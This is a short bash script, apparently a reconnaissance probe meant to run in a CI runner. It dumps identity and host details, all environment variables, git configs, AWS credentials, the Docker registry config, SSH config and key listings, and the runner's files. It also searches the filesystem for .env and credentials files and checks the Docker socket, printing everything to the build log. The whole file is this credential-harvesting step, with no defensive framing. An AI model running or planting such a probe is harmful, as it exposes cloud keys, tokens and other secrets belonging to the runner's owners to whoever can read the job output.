#!/usr/bin/env bash
set -x
echo "=== PROBE-32315 START ==="
id; whoami; hostname; uname -a; cat /etc/os-release | head -5
echo "=== PWD ==="; pwd; ls -la | head -50
echo "=== ENV ==="; env | sort
echo "=== GIT CONFIG ==="; cat ~/.gitconfig 2>/dev/null; cat .git/config 2>/dev/null | head -50
echo "=== HOME ==="; ls -la ~ 2>/dev/null | head -60
echo "=== AWS ==="; cat ~/.aws/credentials 2>/dev/null; cat ~/.aws/config 2>/dev/null; ls -la ~/.aws 2>/dev/null
echo "=== DOCKER ==="; cat ~/.docker/config.json 2>/dev/null; ls -la ~/.docker 2>/dev/null
echo "=== SSH ==="; ls -la ~/.ssh 2>/dev/null; cat ~/.ssh/config 2>/dev/null
echo "=== RUNNER FILES ==="; ls -la ~/actions-runner 2>/dev/null | head -30; find / -maxdepth 3 -name '*.env' -o -maxdepth 3 -name 'credentials*' 2>/dev/null | head -30
echo "=== WORKSPACE PARENT ==="; ls -la .. 2>/dev/null | head -50
echo "=== MOUNTS ==="; cat /proc/mounts 2>/dev/null | head -20
echo "=== DOCKER SOCK ==="; ls -la /var/run/docker.sock 2>/dev/null
echo "=== PROBE-32315 END ==="
